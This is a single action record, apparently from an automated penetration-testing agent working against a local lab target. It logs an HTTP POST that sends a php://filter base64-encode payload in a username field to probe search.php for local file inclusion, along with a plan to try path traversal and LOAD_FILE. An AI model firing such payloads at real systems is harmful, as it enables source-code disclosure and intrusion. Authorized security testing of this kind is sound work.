# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response contains base64-encoded PHP source then LFI confirmed; if 77B filtered or 372B normal form then not exploitable via this vector","directly_call_identifier":"lfi_php_filter_search","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=php://filter/convert.base64-encode/resource=index.php","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"next_movements":[{"content":"测试 search.php 和 login.php 的 username 参数是否接受 php://filter、路径遍历、LOAD_FILE 等非 SQL 注入向量","id":"lfi_test_vector","op":"add"}]}
```

